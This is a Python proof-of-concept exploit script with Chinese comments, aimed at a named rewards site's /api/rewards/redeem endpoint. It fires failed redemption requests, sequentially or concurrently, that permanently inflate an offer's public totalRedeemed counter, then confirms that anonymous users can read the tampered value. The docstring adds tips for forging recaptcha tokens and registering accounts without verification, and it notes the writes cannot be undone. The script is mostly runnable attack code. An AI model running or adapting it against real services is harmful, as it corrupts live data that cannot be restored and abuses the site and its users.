#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RefillArena POST /api/rewards/redeem —— 余额校验失败分支仍递增 totalRedeemed 的验证脚本

原理
----
/api/rewards/redeem 的余额门是 fail-closed 的（积分不足直接 400 {"error":"Insufficient points"}），
但该失败分支仍对目标 offer 文档执行 totalRedeemed += 1 的持久写入（updatedAt 同步后移）。
用户侧 /api/user/points 的 redeemed 恒 0、/api/rewards/my-rewards 恒空 —— 说明这次写入与
真实兑换记账完全脱节，totalRedeemed 被写成了"尝试次数"而字段语义是"已兑换数"。

前置
----
1) 任意普通登录账号的 NextAuth 会话 cookie：__Secure-next-auth.session-token=<值>
   （同站注册零门槛：Web 端 recaptchaToken 可伪造；或走 App 端 /api/mobile/auth method=register 零验证建号）
2) 目标 offerId 取自零鉴权的 GET /api/reward-offers（24 位 hex 的 _id）
3) 必须直连：requests 用 Session.trust_env=False（该站经平台代理 TLS 握手失败）
4) ⚠️ 副作用不可回滚：该端点没有删除/清零方法，发几次就永久 +几次。先决定发几发。

用法
----
    python3 refillarena_redeem_counter.py --base https://<target> \
        --cookie '__Secure-next-auth.session-token=<session>' [--offer <id>] [--n 3] [--concurrency 0]
"""
import argparse
import json
import sys
import time
from concurrent.futures import ThreadPoolExecutor

import requests


def make_session(cookie: str) -> requests.Session:
    s = requests.Session()
    s.trust_env = False                      # 关键：不走环境代理
    s.verify = False
    s.headers.update({
        "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
        "Cookie": cookie,
        "Content-Type": "application/json",
        "Accept": "application/json",
    })
    return s


def get_offers(s: requests.Session, base: str):
    r = s.get(f"{base}/api/reward-offers", timeout=30)
    r.raise_for_status()
    return r.json()


def pick_offer(offers, want=None):
    if want:
        for o in offers:
            if o.get("_id") == want:
                return o
        raise SystemExit(f"offerId {want} not in /api/reward-offers")
    # 默认挑一个在架的、totalRedeemed 最小的，便于观察增量
    return sorted(offers, key=lambda o: o.get("totalRedeemed", 0))[0]


def read_counter(offers, oid):
    for o in offers:
        if o.get("_id") == oid:
            return o.get("totalRedeemed"), o.get("updatedAt")
    return None, None


def redeem(s: requests.Session, base: str, oid: str):
    r = s.post(f"{base}/api/rewards/redeem", data=json.dumps({"offerId": oid}), timeout=30)
    return r.status_code, r.text, r.headers


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<target>")
    ap.add_argument("--cookie", required=True, help="__Secure-next-auth.session-token=...")
    ap.add_argument("--offer", default=None, help="目标 offerId（默认取计数最小的在架 offer）")
    ap.add_argument("--n", type=int, default=3, help="失败请求发数（每发都会永久 +1）")
    ap.add_argument("--concurrency", type=int, default=0, help=">0 时改为并发 n 发（近似 Barrier 起跑）")
    ap.add_argument("--silent", type=int, default=0, help=">0 时先静默采样 N 秒（每 15s 一次）观察自然漂移")
    args = ap.parse_args()
    base = args.base.rstrip("/")

    s = make_session(args.cookie)

    # 0) 会话自证
    r = s.get(f"{base}/api/auth/session", timeout=30)
    print(f"[0] session      {r.status_code} {r.text[:200]}")

    # 1) 基线：三个面都要记
    r = s.get(f"{base}/api/user/points", timeout=30)
    print(f"[1] points       {r.status_code} {r.text}")
    r = s.get(f"{base}/api/rewards/my-rewards", timeout=30)
    print(f"[1] my-rewards   {r.status_code} {r.text}")
    offers = get_offers(s, base)
    offer = pick_offer(offers, args.offer)
    oid = offer["_id"]
    before, upd_before = read_counter(offers, oid)
    print(f"[1] offer        {oid} '{offer.get('title') or offer.get('name')}' "
          f"pointsCost={offer.get('pointsCost')} totalRedeemed={before} updatedAt={upd_before}")

    # 1b) 静默窗（可选）：证明没有自然漂移
    if args.silent > 0:
        t0 = time.time()
        while time.time() - t0 < args.silent:
            cur, _ = read_counter(get_offers(s, base), oid)
            print(f"[1b] silent sample {cur}")
            time.sleep(15)
        after_silent, _ = read_counter(get_offers(s, base), oid)
        print(f"[1b] silent drift = {after_silent - before} (期望 0)")
        before = after_silent

    # 2) 打失败请求
    results = []
    if args.concurrency > 0:
        def one(_):
            return redeem(s, base, oid)
        with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
            results = list(ex.map(one, range(args.n)))
    else:
        for i in range(args.n):
            st, body, hdr = redeem(s, base, oid)
            results.append((st, body, hdr))
            print(f"[2] #{i} {st} {body}  "
                  f"ratelimit={hdr.get('X-RateLimit-Remaining')} retry_after={hdr.get('Retry-After')}")
            time.sleep(0.3)

    codes = {}
    for st, _, _ in results:
        codes[st] = codes.get(st, 0) + 1
    print(f"[2] status histogram {codes}  (期望全部 400 Insufficient points)")

    # 3) 回读：计数必须 +n
    offers2 = get_offers(s, base)
    after, upd_after = read_counter(offers2, oid)
    print(f"[3] totalRedeemed {before} -> {after}  delta={after - before} (期望 {args.n})")
    print(f"[3] updatedAt     {upd_before} -> {upd_after}")

    # 4) 用户侧记账必须没变
    r = s.get(f"{base}/api/user/points", timeout=30)
    print(f"[4] points       {r.status_code} {r.text}  (期望 redeemed 仍为 0)")
    r = s.get(f"{base}/api/rewards/my-rewards", timeout=30)
    print(f"[4] my-rewards   {r.status_code} {r.text}  (期望仍为 [])")

    # 5) 匿名可读：污染后的计数对外公开可见
    anon = requests.Session()
    anon.trust_env = False
    anon.verify = False
    anon.headers.update({"User-Agent": s.headers["User-Agent"]})
    r = anon.get(f"{base}/api/reward-offers", timeout=30)
    a_after, _ = read_counter(r.json(), oid)
    print(f"[5] anon read    {r.status_code} totalRedeemed={a_after}")

    # 结论
    ok = (codes == {400: args.n}) and (after - before == args.n)
    print("\nRESULT:", "VULNERABLE" if ok else "NOT CONFIRMED",
          "— 全部 400 却精确 +%d，且 points/my-rewards 未变" % (after - before))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())